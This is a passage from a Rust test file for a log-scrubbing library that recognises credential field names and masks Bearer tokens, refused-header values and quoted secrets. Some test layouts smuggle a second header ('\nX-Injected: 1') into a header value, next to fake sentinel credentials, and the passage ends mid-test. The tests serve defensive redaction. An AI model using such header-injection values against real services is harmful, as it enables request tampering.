// Project:   grippo
// File:      crates/grippo/src/sub/scrub/scrub/field/tests.rs
// Purpose:   Credential names and text masking, against the shared corpus
// Language:  Rust
//
// License:   Apache-2.0
// Copyright: (c) 2026 HYPERI PTY LIMITED

#![allow(
    clippy::literal_string_with_formatting_args,
    reason = "the corpus marks placeholders as {secret}, filled by replace"
)]

use std::collections::HashSet;
use std::time::{Duration, Instant};

use proptest::prelude::*;
use serde_json::Value;

use super::*;

#[test]
fn words_split_on_case_digits_and_separators() {
    assert_eq!(joined_words("secretAccessKey"), "secret_access_key");
    assert_eq!(joined_words("HTTPServerKey"), "http_server_key");
    assert_eq!(joined_words("ABCdef"), "ab_cdef");
    assert_eq!(joined_words("x-api-key"), "x_api_key");
    assert_eq!(joined_words("ssl.key.pem"), "ssl_key_pem");
    assert_eq!(joined_words("s3_secret"), "s_3_secret");
    assert_eq!(joined_words("PGPASSWORD"), "pgpassword");
    assert_eq!(joined_words("__"), "");
    // Letters of any script are word characters, so `\u{e4}` doesn't split a word.
    assert_eq!(joined_words("p\u{e4}ssword"), "p\u{e4}ssword");
    assert_eq!(joined_words("db\u{c4}Password"), "db_\u{e4}_password");
    assert_eq!(joined_words("\u{5bc6}\u{78bc}_x"), "\u{5bc6}\u{78bc}_x");
    assert_eq!(
        joined_words("\u{41f}\u{410}\u{420}\u{41e}\u{41b}\u{42c}"),
        "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}"
    );
    assert_eq!(joined_words("a\u{200b}b\u{a0}c"), "a_b_c");
}

#[test]
fn every_spelling_of_a_term_is_one_term() {
    let matcher =
        CredentialMatcher::new(["token", "access_token", "api-key", "apiKey", "API_KEY"]).unwrap();
    assert_eq!(matcher.terms, ["accesstoken", "apikey", "token"]);
}

#[test]
fn an_empty_matcher_names_nothing() {
    let matcher = CredentialMatcher::new(Vec::<String>::new()).unwrap();
    assert!(matcher.is_empty());
    assert!(!matcher.matches("password", ""));
}

#[test]
fn a_parent_qualifies_only_a_bare_name() {
    // A caller's term counts though the built-in ones keep the name.
    let matcher = CredentialMatcher::new(["terminal_session_id"]).unwrap();
    assert!(matcher.matches("TerminalSessionId", ""));
    assert_eq!(joined_words("pass\x1b[1;32mword"), "password");
    for name in ["pass\x1b[0mword", "sec\x1b[31mret", "tok\x1b[0men"] {
        assert!(is_credential_name(name, ""), "{name:?}");
    }
    let matcher = CredentialMatcher::new(["tls_key"]).unwrap();
    assert!(matcher.matches("KEY", "tls"));
    assert!(!matcher.matches("KEY", ""));
    assert!(!matcher.matches("keyring", "tls"));
}

/// `text` as the one pass `find` leaves it, and what it wrote.
fn one_pass(text: &str, find: fn(&mut Masked<'_, '_>)) -> (Cow<'_, str>, Written) {
    let mut n = Written::default();
    let got = pass(
        text.into(),
        (Mask::plain("M"), CredentialMatcher::default_terms()),
        &mut n,
        &mut Open::default(),
        find,
    );
    (got, n)
}

#[test]
fn bearer_needs_a_word_boundary_space_and_token() {
    for (text, want) in [
        ("Bearer abc", "Bearer M"),
        ("BEARER abc", "BEARER M"),
        ("sent 'Bearer abc' twice", "sent 'Bearer M' twice"),
        ("f(b'Bearer abc'), ok", "f(b'Bearer M'), ok"),
        ("'Bearer abc'def ok", "'Bearer M"),
        ("don't Bearer abc' ok", "don't Bearer M ok"),
        ("'Bearer ' ok", "'Bearer ' ok"),
        ("x bearer   abc def", "x bearer   M def"),
        ("unbearer abc", "unbearer abc"),
        ("bearer", "bearer"),
        ("bearer ", "bearer "),
        ("bearerabc", "bearerabc"),
        ("no token here", "no token here"),
        // A `"` that opens the token.
        ("Bearer \"x1\"", "Bearer M"),
        ("sent BEARER  \"x1\" to api", "sent BEARER  M to api"),
        ("sent bearer\t\"a b\", u=1", "sent bearer\tM u=1"),
        ("Bearer b\"x1\" ok", "Bearer M ok"),
        ("Bearer Some(\"x1\") ok", "Bearer M ok"),
        ("Bearer Some(b\"x1\") ok", "Bearer M ok"),
        ("Bearer \"'x1'\" ok", "Bearer M ok"),
        ("Bearer token=\"x1\" ok", "Bearer M ok"),
        ("Bearer realm=\"x1\", e=\"y\"", "Bearer M e=\"y\""),
        ("f(b'Bearer \"x1\"'), ok", "f(b'Bearer M'), ok"),
        ("-H 'X: Bearer \"x1\"' ok", "-H 'X: Bearer M ok"),
        ("Bearer \"x1 to api\nok", "Bearer M\nok"),
        ("the bearer \"Ann Lee\" may", "the bearer M may"),
        // One that closes the string holding the word, or opens no token.
        (r#"t="Bearer" expires=1"#, r#"t="Bearer" expires=1"#),
        (r#"t="a Bearer " n="y""#, r#"t="a Bearer " n="y""#),
        (r#"["Bearer ", "x"]"#, r#"["Bearer ", "x"]"#),
        ("Bearer\n\"x1\"", "Bearer\n\"x1\""),
        ("Bearer\r\"x1\"", "Bearer\r\"x1\""),
        ("Bearer \"\" ok", "Bearer \"\" ok"),
    ] {
        let (got, n) = one_pass(text, mask_bearer);
        assert_eq!(got, want);
        assert_eq!(one_pass(want, mask_bearer).0, want);
        assert_eq!(matches!(got, Cow::Borrowed(_)), n.count == 0, "{text}");
    }
}

/// Scheme-and-credential values a refused header holds, each masked whole.
const REFUSED_CREDENTIALS: [&str; 3] = [
    "SSWS sentinel-ssws-4c1d",
    "Bearer sentinel-bearer-9e2a",
    "Basic c2VudGluZWwtYmFzaWMtN2Iz",
];

#[test]
fn a_refused_header_value_masks_whole_with_its_quotes_kept() {
    let layouts: &[(&str, &str)] = &[
        (
            r"Illegal header value b'{v}\nX-Injected: 1'",
            "Illegal header value b'M'",
        ),
        (
            r"Illegal header value '{v}\nX-Injected: 1'",
            "Illegal header value 'M'",
        ),
        (
            r#"Illegal header value b"{v}\nX-Injected: it's""#,
            r#"Illegal header value b"M""#,
        ),
        (
            r#"ProtocolError("Illegal header value b'{v}\\nX-Injected: 1'")"#,
            r#"ProtocolError("Illegal header value b'M'")"#,
        ),
        ("Illegal header value b'{v}", "Illegal header value b'M'"),
        (
            "Illegal header value b'{v}\nnext line",
            "Illegal header value b'M'\nnext line",
        ),
        (
            "ILLEGAL HEADER VALUE B'{v}' then",
            "ILLEGAL HEADER VALUE B'M' then",
        ),
        (
            r"ValueError: Illegal header value b'{v}\r\n' (retry 1 of 3)",
            "ValueError: Illegal header value b'M' (retry 1 of 3)",
        ),
        (
            r#"ValueError: Illegal header value b"it's {v}\n", closing"#,
            r#"ValueError: Illegal header value b"M", closing"#,
        ),
        (
            "x: illegal header value '{v}', '{v}'",
            "x: illegal header value 'M', '{v}'",
        ),
        (
            "InvalidHeader: Invalid leading whitespace, reserved character(s), or return character(s) in header value: ' {v}'",
            "InvalidHeader: Invalid leading whitespace, reserved character(s), or return character(s) in header value: 'M'",
        ),
        (
            r"reserved character(s), or returncharacter(s) in header value: b'{v}\n'",
            "reserved character(s), or returncharacter(s) in header value: b'M'",
        ),
        (
            r#"Get "https://h.example/": net/http: invalid header field value "{v}\n" for key Authorization"#,
            r#"Get "https://h.example/": net/http: invalid header field value "M" for key Authorization"#,
        ),
        (
            r#"http2: invalid header: invalid header field value "a\"{v}""#,
            r#"http2: invalid header: invalid header field value "M""#,
        ),
        (
            r#"invalid HTTP header value "{v}\x00" for header "x-session""#,
            r#"invalid HTTP header value "M" for header "x-session""#,
        ),
        (
            r#"{"msg":"net/http: invalid header field value \"{v}\\n\" for key X","n":1}"#,
            r#"{"msg":"net/http: invalid header field value \"M\" for key X","n":1}"#,
        ),
        (
            r#"{"msg":"Illegal header value b\"it's {v}\"","n":1}"#,
            r#"{"msg":"Illegal header value b\"M\"","n":1}"#,
        ),
        (
            r#"{"msg":"invalid header field value \"{v}","n":1}"#,
            r#"{"msg":"invalid header field value \"M\"","n":1}"#,
        ),
        (
            r#"{"msg":"return character(s) in header value: '{v}","n":1}"#,
            r#"{"msg":"return character(s) in header value: 'M'","n":1}"#,
        ),
        (
            r#"{"msg":"return character(s) in header value: 'a\\'{v}'","n":1}"#,
            r#"{"msg":"return character(s) in header value: 'M'","n":1}"#,
        ),
        (
            r#"{"msg":"return character(s) in header value: 'a\\' {v}'","n":1}"#,
            r#"{"msg":"return character(s) in header value: 'M'","n":1}"#,
        ),
        (
            r#"{"log":"{\"msg\":\"invalid header field value \\\"{v}\\\" for X\"}"}"#,
            r#"{"log":"{\"msg\":\"invalid header field value \\\"M\\\" for X\"}"}"#,
        ),
        (
            r#"invalid header field value "a; Illegal header value b"{v}""#,
            r#"invalid header field value "M""#,
        ),
        (
            r#"invalid header field value "a; Illegal header value b" {v}""#,
            r#"invalid header field value "M""#,
        ),
        (r"Illegal header value b'{v}\", "Illegal header value b'M'"),
    ];
    let refused = layouts.iter().map(|&(l, w)| (l.to_owned(), w.to_owned()));
    let invalid = refused.clone().map(|(layout, want)| {
        let word = |t: &str| t.replace("llegal", "nvalid").replace("LLEGAL", "NVALID");
        (word(&layout), word(&want))
    });
    for (layout, want) in refused.chain(invalid) {
        for credential in REFUSED_CREDENTIALS {
            let text = layout.replace("{v}", credential);
            let (got, n) = one_pass(&text, mask_refused_headers);
            assert_eq!(got, want.replace("{v}", credential), "{text}");
            assert_eq!(n.count, 1, "{text}");
            if !want.contains("{v}") {
                let whole = mask_text(&text, CredentialMatcher::default_terms(), "M");
                assert_eq!(whole, got, "{text}");
            }
        }
    }
    for value in ["hunter2 ", ""] {
        let text = format!("Illegal header value b'{value}'");
        let (got, _) = one_pass(&text, mask_refused_headers);
        assert_eq!(got, "Illegal header value b'M'");
    }
    let shortest = REFUSED_HEADERS.iter().map(|head| head.len()).min();
    assert_eq!(shortest, Some(REFUSED_HEADERS[0].len()));
}

#[test]
fn text_that_is_not_a_refused_header_value_is_left_alone() {
    for text in [
        "Illegal header name b'X Bad' and illegal header value without a quote",
        "xillegal header value 'secret'",
        "illegal_header value 'secret'",
        "illegal header value  'secret'",
        "illegal header valueb'secret'",
        "illegal header value bb'secret'",
        "illegal header value",
        "",
        "header value 'v'",
        "in header value: 'v'",
        "invalid header value: 'v'",
        "invalid header field value 7",
        "net/http: invalid header field name \"X Bad\"",
        "net/http: invalid header field value for \"X-Api\"",
        "invalid HTTP header value for header \"X-Api\"",
        "or return character(s) in header name: ' X'",
        "nonreturn character(s) in header value: 'v'",
    ] {
        let (got, n) = one_pass(text, mask_refused_headers);
        assert!(matches!(got, Cow::Borrowed(_)), "{text}");
        assert_eq!(n.count, 0, "{text}");
    }
}

/// The regex that defines a refused header value, one alternative per quote. A quote after
/// another head, or with a word character after it, is inside the value.
static REFUSED_REGEX: LazyLock<regex_automata::meta::Regex> = LazyLock::new(|| {
    let head = r"\b(?:(?:illegal|invalid(?: http)?) header value |invalid header field value |return ?character\(s\) in header value: )b?";
    let value = |q: char| {
        format!(r"{q}(?:[\\{q}]?{head}{q}|[^{q}\\\n]|\\.|{q}[\p{{Alphabetic}}\p{{N}}_])*[\\{q}]?")
    };
    let pattern = format!("(?i){head}(?:{}|{})", value('\''), value('"'));
    regex_automata::meta::Regex::new(&pattern).expect("the reference regex builds")
});

/// [`mask_refused_headers`] as [`REFUSED_REGEX`] reads.
fn reference_refused_headers(text: &str, mask: &str) -> (String, usize) {
    let mut out = String::new();
    let mut copied = 0;
    let mut n = 0;
    for found in REFUSED_REGEX.find_iter(text) {
        let matched = &text[found.range()];
        let open = matched
            .find(['\'', '"'])
            .expect("a match holds its opening quote");
        out.push_str(&text[copied..=found.start() + open]);
        out.push_str(mask);
        out.push_str(&matched[open..=open]);
        copied = found.end();
        n += 1;
    }
    out.push_str(&text[copied..]);
    (out, n)
}

const REFUSED_PIECES: [&str; 19] = [
    "Invalid header value ",
    "invalid header field value ",
    "invalid HTTP header value ",
    "return character(s) in header value: ",
    "returncharacter(s) in header value: b\"",
    "illegal header value ",
    "Illegal Header VALUE ",
    "illegal header value b'",
    "b",
    "B",
    "'",
    "\"",
    "\\",
    "\n",
    "x",
    " ",
    "_",
    "\u{e9}",
    "v",
];

proptest! {
    #![proptest_config(ProptestConfig::with_cases(20_000))]

    #[test]
    fn a_refused_header_value_masks_as_its_regex_reads(
        parts in proptest::collection::vec(proptest::sample::select(REFUSED_PIECES.to_vec()), 0..16)
    ) {
        let text = parts.concat();
        // The regex reads no string around the value, so the JSON test holds these.
        let opens = ["value \\", "value: \\", "value b\\", "value: b\\"];
        if opens.iter().any(|open| text.to_ascii_lowercase().contains(open))
            || (text.contains('"') && text.contains(r"\\"))
        {
            return Ok(());
        }
        let (got, n) = one_pass(&text, mask_refused_headers);
        let (want, count) = reference_refused_headers(&text, "M");
        prop_assert_eq!(got.as_ref(), want.as_str());
        prop_assert_eq!(n.count, count);
        // Each token sits where the mask was written.
        prop_assert!(n.spans.iter().all(|s| got[s.clone()].starts_with('M')));
    }

    #[test]
    fn a_refused_header_value_in_a_json_string_masks_as_it_does_plain(
        parts in proptest::collection::vec(proptest::sample::select(REFUSED_PIECES.to_vec()), 0..16)
    ) {
        let text = parts.concat().replace('\n', "x");
        let record = serde_json::json!({ "msg": text, "n": 1 }).to_string();
        let (got, _) = one_pass(&record, mask_refused_headers);
        let got: serde_json::Value = serde_json::from_str(&got).expect("the record still parses");
        let (want, _) = one_pass(&text, mask_refused_headers);
        prop_assert_eq!(&got["msg"], want.as_ref());
        prop_assert_eq!(&got["n"], 1);
    }
}

#[test]
fn unchanged_text_is_not_copied() {
    let matcher = CredentialMatcher::default_terms();
    let line = "processed 1200 records from topic raw_events";
    assert!(matches!(mask_text(line, matcher, "M"), Cow::Borrowed(_)));
}

#[test]
fn a_quoted_value_closes_at_its_first_unescaped_quote_else_its_next() {
    let end =
        |text, from, multiline| quoted_value_end(text, from, multiline, &mut Ahead::default());
    assert_eq!(end(r#""a\"b" x"#, 0, true), Some(6));
    assert_eq!(end(r#""abc\"}"#, 0, true), Some(6));
    assert_eq!(end(r"'a\' b", 0, false), Some(4));
    assert_eq!(end("\"a\\\nb\"", 0, true), Some(6));
    assert_eq!(end("\"a\\\nb\"", 0, false), None);
    assert_eq!(end("\"a\\\"\nb\"", 0, false), Some(4));
    assert_eq!(end("\"abc", 0, true), None);
    assert_eq!(end("\"abc\\", 0, true), None);
    assert_eq!(end(r#""a`"" x"#, 0, true), Some(5));
    assert_eq!(end(r#""a\`" x"#, 0, true), Some(5));
}

#[test]
fn a_single_quoted_value_an_escape_leaves_open_masks_to_its_next_quote() {
    let defaults = CredentialMatcher::default_terms();
    assert_eq!(
        mask_text(r"password: 'a b\' next", defaults, "M"),
        "password: 'M' next"
    );
    assert_eq!(
        mask_text(r"password='a b\' next", defaults, "M"),
        "password='M' next"
    );
}

fn wrapper(text: &str, from: usize) -> (Option<usize>, Option<usize>) {
    Values::new(text, &mut Open::default()).wrapper(from, Enclosed::default())
}

#[test]
fn a_wrapper_closes_at_its_own_parenthesis() {
    assert_eq!(wrapper("Some(\"a)b\") rest", 0), (Some(11), Some(11)));
    assert_eq!(wrapper("f(g(x), y) rest", 0), (Some(10), Some(10)));
    assert_eq!(wrapper("(x)", 0), (Some(3), Some(3)));
    assert_eq!(wrapper("(abcdef, hunter2xyz) ok", 0), (Some(20), Some(20)));
    assert_eq!(wrapper("name (x)", 0), (None, None));
    // A bare `(` that doesn't close is text.
    assert_eq!(wrapper("(x y", 0), (None, None));
}

#[test]
fn a_wrapper_that_never_closes_runs_to_the_end_of_the_text() {
    assert_eq!(wrapper("Some(\"never closes", 0), (None, Some(18)));
    assert_eq!(wrapper("Some(a\nb\n", 0), (None, Some(8)));
}

#[test]
fn a_string_with_no_unescaped_close_closes_at_its_next_quote_and_no_pass_replaces_it() {
    assert_eq!(wrapper(r#"Some("a\") x"#, 0), (None, Some(10)));
    assert_eq!(wrapper(r"T(v='a\') x", 0), (None, Some(9)));
}

#[test]
fn a_name_starting_with_a_digit_runs_to_its_close_and_no_pass_replaces_it() {
    assert_eq!(wrapper("1(a b) c", 0), (None, Some(6)));
    assert_eq!(wrapper("\u{661}(a b) c", 0), (None, Some(7)));
}

/// A wrapper named in another script is read whole, as an ASCII one is.
#[test]
fn a_wrapper_named_in_any_script_masks_its_whole_value() {
    let defaults = CredentialMatcher::default_terms();
    for name in [
        "Secret",
        "Contrase\u{f1}a",
        "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
        "\u{5bc6}\u{7801}_v2",
    ] {
        let value = format!("{name}(\"a b\")");
        assert_eq!(
            wrapper(&format!("{value} rest"), 0),
            (Some(value.len()), Some(value.len())),
            "{name}"
        );
        assert_eq!(
            mask_text(&format!("token={value} next"), defaults, "M"),
            "token=M next",
            "{name}"
        );
    }
    assert_eq!(
        mask_text("password: (abcdef, hunter2xyz) ok", defaults, "M"),
        "password: M ok"
    );
}

/// A count under a short term's plural reads as a number in any script's
/// digits, so `max_tokens` holding Arabic-Indic or full-width digits is a
/// count as `10` is, and a value that isn't all digits is still a credential.
#[test]
fn a_count_in_any_scripts_digits_is_a_count() {
    let defaults = CredentialMatcher::default_terms();
    let mut buf = Spellings::default();
    for (value, credential) in [
        ("10", false),
        ("\u{661}\u{660}", false),
        ("\"\u{ff11}\u{ff12}.\u{ff15}\"", false),
        ("-\u{967}\u{966}", false),
        ("\u{661}\u{660}a", true),
        ("\u{661}.", true),
        ("\u{bd}", true),
        ("tok", true),
    ] {
        assert_eq!(
            defaults.matches_value("max_tokens", "", value.as_bytes(), &mut buf),
            credential,
            "{value:?}"
        );
    }
}

#[test]
fn the_last_closable_quote_has_an_even_run_of_backslashes_before_it() {
    assert_eq!(last_closable(r#"a"b\"c"#, b'"'), Some(1));
    assert_eq!(last_closable(r#"a"b\\"c"#, b'"'), Some(5));
    assert_eq!(last_closable(r#"\"\""#, b'"'), None);
    assert_eq!(last_closable("abc", b'\''), None);
}

#[test]
fn a_wrapped_value_closes_within_4096_bytes() {
    let defaults = CredentialMatcher::default_terms();
    for (value, whole) in [
        (format!("f({}b)", "a ".repeat(2046)), true),
        (format!("f({}bc)", "a ".repeat(2046)), false),
        (format!("f({}a)", "\u{e9} ".repeat(1364)), true),
        (format!("f({}ab)", "\u{e9} ".repeat(1364)), false),
    ] {
        let expected = if whole { "token=M next" } else { "token=M" };
        assert_eq!(
            mask_text(&format!("token={value} next"), defaults, "M"),
            expected
        );
        let reach = if whole { value.len() } else { value.len() + 5 };
        assert_eq!(
            wrapper(&format!("{value} next"), 0),
            (whole.then_some(value.len()), Some(reach))
        );
    }
}

/// The first quote matching the one at `at` that no backslash escapes and no
/// second quote inside the value doubles or backtick in a `"` string escapes,
/// anywhere after it, or the first quote so skipped when that one opens a
/// value, or a line break or the end of the text comes first.
fn reference_escaped_close(text: &str, at: usize) -> Option<usize> {
    let quote = char::from(text.as_bytes()[at]);
    let mut chars = text[at + 1..].char_indices().peekable();
    let mut first = None;
    let mut last = '\0';
    let mut prev = '\0';
    // Running out after a doubled quote ends the value there, short
    // of the close, unless what lies between may start a pair or close a container.
    let ran_out = |first: Option<usize>, end: usize| {
        first.map(|first| {
            if text[first..end].contains(['=', ':', ',', ';', '}', ']']) {
                first
            } else {
                end - 1
            }
        })
    };
    while let Some((i, c)) = chars.next() {
        if c == '\n' && first.is_some() {
            return ran_out(first, at + 1 + i);
        }
        let blank_before = matches!(prev, ' ' | '\t');
        prev = c;
        let doubled = c == quote && i > 0 && chars.peek().map(|&(_, n)| n) == Some(quote);
        let ticked = c == '`' && quote == '"' && chars.peek().map(|&(_, n)| n) == Some(quote);
        if c == '\\' || doubled || ticked {
            let skipped = chars.next();
            if let Some((j, '\n')) = skipped
                && first.is_some()
            {
                return ran_out(first, at + 1 + j);
            }
            if doubled || ticked {
                let skipped = at + 1 + i + usize::from(ticked);
                first.get_or_insert(skipped);
            }
            last = skipped.map_or(c, |(_, n)| n);
            prev = last;
        } else if c == quote {
            let mut ahead = chars.clone().map(|(_, n)| n);
            let ends = ahead
                .next()
                .is_none_or(|n| reference_ends_value(n, ahead.next()));
            return Some(
                first
                    .filter(|_| matches!(last, '=' | ':' | ',' | ';') || blank_before || !ends)
                    .unwrap_or(at + 1 + i),
            );
        } else if !matches!(c, ' ' | '\t') {
            last = c;
        }
    }
    ran_out(first, text.len())
}

/// Whether `c`, then `then`, may follow a value's closing quote.
fn reference_ends_value(c: char, then: Option<char>) -> bool {
    c.is_whitespace()
        || ('\u{1c}'..='\u{1f}').contains(&c)
        || matches!(
            c,
            ',' | ';' | ')' | '}' | ']' | '&' | '|' | '>' | '"' | '\''
        )
        || (c == '\\' && matches!(then, Some('"' | 'n' | 'r' | 't')))
}

/// The `Name(...)` value at `from`, read one character at a time, as a check on the walk.
fn reference_wrapper(text: &str, from: usize) -> (Option<usize>, Option<usize>) {
    let name_len: usize = text[from..]
        .chars()
        .take_while(|c| c.is_alphanumeric() || *c == '_')
        .map(char::len_utf8)
        .sum();
    if !text[from + name_len..].starts_with('(') {
        return (None, None);
    }
    let never = if name_len == 0 {
        (None, None)
    } else {
        (
            None,
            Some(text.strip_suffix('\n').map_or(text.len(), str::len)),
        )
    };
    let mut limit = text.len().min(from + MAX_WRAPPER_LEN);
    while !text.is_char_boundary(limit) {
        limit -= 1;
    }
    let walk = |apostrophes: bool| {
        let mut depth = 0;
        let mut escaped = false;
        let mut at = from + name_len;
        while at < limit {
            let c = text[at..].chars().next().unwrap_or_default();
            match c {
                '(' => depth += 1,
                ')' => {
                    depth -= 1;
                    if depth == 0 {
                        return Some((at + 1, escaped));
                    }
                }
                '\'' if apostrophes && text.as_bytes()[at - 1].is_ascii_alphanumeric() => {}
                '"' | '\'' => {
                    let close = reference_escaped_close(text, at).or_else(|| {
                        escaped = true;
                        text[at + 1..].find(c).map(|i| at + 1 + i)
                    });
                    match close {
                        Some(close) if close < limit => at = close,
                        _ => return None,
                    }
                }
                _ => {}
            }
            at += c.len_utf8();
        }
        None
    };
    let Some((end, escaped)) = walk(false).or_else(|| walk(true)) else {
        return never;
    };
    let digit = text[from..].chars().next().is_some_and(char::is_numeric);
    ((!escaped && !digit).then_some(end), Some(end))
}

const WRAPPER_ALPHABET: [&str; 20] = [
    "a", "_", "1", "(", "(", ")", ")", "\"", "\"", "'", "'", "\\", "\\", " ", "\n", "x(", "\u{e9}",
    "\u{661}", "`", "=",
];

proptest::proptest! {
    #![proptest_config(proptest::prelude::ProptestConfig::with_cases(5_000))]

    #[test]
    fn a_wrapped_value_ends_where_a_character_scan_ends_it(
        parts in proptest::collection::vec(proptest::sample::select(WRAPPER_ALPHABET.to_vec()), 0..40)
    ) {
        let text = parts.concat();
        for (from, _) in text.char_indices() {
            proptest::prop_assert_eq!(
                Values::new(&text, &mut Open::default()).wrapper(from, Enclosed::default()),
                reference_wrapper(&text, from),
                "{:?} at {}", text, from
            );
        }
    }
}

const JSON_PIECES: [&str; 16] = [
    "\"", "\"", "\"", "\"a\": ", "\"b\", ", "{\"", "\\\"", "\\\\", "'", "[", "]", "(", ")", "{",
    "\n", "x, ",
];

proptest::proptest! {
    #![proptest_config(proptest::prelude::ProptestConfig::with_cases(5_000))]

    /// What is open at a place is the same whether the text is read a byte at a time or in one go,
    /// which takes a JSON string's two quotes together.
    #[test]
    fn what_is_open_is_the_same_read_in_one_go(
        parts in proptest::collection::vec(proptest::sample::select(JSON_PIECES.to_vec()), 0..40)
    ) {
        let text = parts.concat();
        let (mut each, mut whole) = (Open::default(), Open::default());
        whole.at(text.as_bytes(), text.len());
        for at in 0..=text.len() {
            let each = each.at(text.as_bytes(), at);
            proptest::prop_assert_eq!(each, whole.at(text.as_bytes(), at), "{:?} at {}", text, at);
        }
    }
}

/// Separators that split a name into words, which a term spells across.
const SPLITS: [&str; 6] = ["", "", "_", "-", ".", " "];

proptest::proptest! {
    #![proptest_config(proptest::prelude::ProptestConfig::with_cases(2_000))]

    /// A term written in any case, split anywhere, with anything around it,
    /// is never ruled out.
    #[test]
    fn a_term_spelled_any_way_is_never_ruled_out(
        term in proptest::sample::select(SENSITIVE_FIELDS.to_vec()),
        cuts in proptest::collection::vec(proptest::sample::select(SPLITS.to_vec()), 32),
        upper in proptest::collection::vec(proptest::bool::ANY, 32),
        around in "[a-z0-9_ ]{0,6}",
    ) {
        let matcher = CredentialMatcher::default_terms();
        let mut name = around.clone();
        for (i, c) in term.chars().filter(char::is_ascii_alphanumeric).enumerate() {
            name.push_str(cuts[i % cuts.len()]);
            name.push(if upper[i % upper.len()] { c.to_ascii_uppercase() } else { c });
        }
        name.push_str(&around);
        let pair = format!("x {name}: v");
        proptest::prop_assert!(matcher.may_name_in(&name, false), "{:?} from {:?}", name, term);
        proptest::prop_assert!(matcher.may_name_in(&pair, false), "{:?}", pair);
    }
}

/// Separators that sit inside a name, `%5B` and `%5d` standing for a bracket.
const ENCODED_SPLITS: [&str; 5] = ["", "_", "-", "%5B", "%5d"];

proptest::proptest! {
    #![proptest_config(proptest::prelude::ProptestConfig::with_cases(5_000))]

    /// A term with an encoding between any two of its letters is never ruled out.
    #[test]
    fn an_encoding_inside_a_term_never_rules_it_out(
        term in proptest::sample::select(SENSITIVE_FIELDS.to_vec()),
        cuts in proptest::collection::vec(proptest::sample::select(ENCODED_SPLITS.to_vec()), 32),
        around in "[a-z0-9_ ]{0,6}",
    ) {
        let matcher = CredentialMatcher::default_terms();
        let mut name = around.clone();
        for (i, c) in term.chars().filter(char::is_ascii_alphanumeric).enumerate() {
            name.push_str(cuts[i % cuts.len()]);
            name.push(c);
        }
        name.push_str(&around);
        let pair = format!("x {name}=v");
        proptest::prop_assert!(matcher.may_name_in_text(&name, false), "{:?} from {:?}", name, term);
        proptest::prop_assert!(matcher.may_name_in_text(&pair, false), "{:?}", pair);
    }
}

#[test]
fn digit_groups_stop_at_a_word() {
    let colon = |rest: &str| rest.starts_with(ends_colon_value);
    for (most, want) in [(3, 3), (10, 7), (11, 11)] {
        let end = digit_groups_end("+61 412 345 on", 3, colon, |at| at <= most);
        assert_eq!(end, Some(want));
    }
    assert_eq!(digit_groups_end("1 (2 3", 1, colon, |_| true), Some(6));
    for (text, want) in [("1 2&3 x=y", 5), ("1 2&x=y", 3)] {
        let end = digit_groups_end(text, 1, ends_equals_value, |_| true);
        assert_eq!(end, Some(want), "{text}");
    }
    assert_eq!(digit_groups_end("1 2", 1, colon, |_| false), None);
}

// Checked against tests/fixtures/scrub/credential_masking_parity.json.

const MASK: &str = "[REDACTED]";

/// The value every `{secret}` in the corpus stands for, built here so no credential sits in source.
fn secret() -> String {
    format!("FAKE-{}-{}", "credname", "X".repeat(12))
}

/// `text` with the corpus placeholders filled in.
fn fill(text: &str, mask: &str) -> String {
    let secret = secret();
    text.replace("{pw}", &format!("p@{secret}"))
        .replace("{secret}", &secret)
        .replace("{window}", &"x".repeat(4096))
        .replace("{mask}", mask)
}

fn corpus() -> Value {
    serde_json::from_str(include_str!(
        "../../../../../../../tests/fixtures/scrub/credential_masking_parity.json"
    ))
    .expect("parse the corpus")
}

/// The narrowing fixture: named cases and term lists the corpus is held to.
fn narrowing() -> toml::Table {
    include_str!("../../../../../../../tests/fixtures/scrub/narrowing_fixtures.toml")
        .parse()
        .expect("parse the narrowing fixture")
}

fn cases<'a>(corpus: &'a Value, section: &str) -> &'a [Value] {
    let cases = corpus[section].as_array().expect("corpus section");
    assert!(!cases.is_empty(), "corpus section {section} is empty");
    cases
}

fn names<'a>(corpus: &'a Value, list: &str) -> Vec<&'a str> {
    corpus["names"][list]
        .as_array()
        .expect("corpus name list")
        .iter()
        .map(|name| name.as_str().expect("name"))
        .collect()
}

/// [`mask_text`] with the default terms and [`MASK`], held to
/// [`may_mask`]: a text it rules out comes back as it went in.
fn masked(text: &str) -> String {
    let out = mask_text(text, CredentialMatcher::default_terms(), MASK).into_owned();
    assert!(out == text || may_mask(text.as_bytes(), false), "{text:?}");
    out
}

fn text_field<'a>(case: &'a Value, field: &str) -> &'a str {
    case[field]
        .as_str()
        .unwrap_or_else(|| panic!("{field} in {case}"))
}

#[test]
fn credential_names_match() {
    let corpus = corpus();
    for list in [
        "credential",
        "spellings_of_api_key",
        "previous_scalo_rs_defaults",
    ] {
        for name in names(&corpus, list) {
            assert!(is_credential_name(name, ""), "{list}: {name}");
        }
    }
}

#[test]
fn a_name_is_a_credential_only_when_its_last_words_spell_a_term() {
    let narrowing = narrowing();
    let list = |name: &str| -> Vec<&str> {
        narrowing["credential_names"][name]
            .as_array()
            .expect("name list")
            .iter()
            .map(|n| n.as_str().expect("name"))
            .collect()
    };
    for name in list("credential") {
        assert!(is_credential_name(name, ""), "credential: {name}");
    }
    for name in list("not_credential") {
        assert!(!is_credential_name(name, ""), "not_credential: {name}");
    }
}

#[test]
fn a_bare_name_takes_its_credential_from_a_credential_named_parent() {
    let narrowing = narrowing();
    let cases = narrowing["parent_cases"].as_array().expect("parent cases");
    assert_ne!(cases.as_slice(), []);
    for case in cases {
        let name = case["name"].as_str().expect("name");
        let parent = case["parent"].as_str().expect("parent");
        let want = case["credential"].as_bool().expect("credential");
        assert_eq!(
            is_credential_name(name, parent),
            want,
            "{name} under {parent}"
        );
    }
}

#[test]
fn a_short_terms_plural_keeps_a_number_and_masks_anything_else() {
    let narrowing = narrowing();
    let matcher = CredentialMatcher::default_terms();
    let mut buf = Spellings::default();
    let cases = narrowing["value_cases"].as_array().expect("value cases");
    assert_ne!(cases.as_slice(), []);
    for case in cases {
        let name = case["name"].as_str().expect("name");
        let value = case["value"].as_str().expect("value");
        let masked = case["masked"].as_bool().expect("masked");
        assert_eq!(
            matcher.matches_value(name, "", value.as_bytes(), &mut buf),
            masked,
            "{name} = {value}"
        );
    }
}

#[test]
fn an_english_term_in_a_sentence_keeps_its_value_and_masks_as_a_key() {
    let m = MASK;
    let cases: [(&str, String); 48] = [
        // `pin` and `otp` mask after any word, prose included.
        ("Your OTP: 482913", format!("Your OTP: {m}")),
        ("Your PIN: 4829", format!("Your PIN: {m}")),
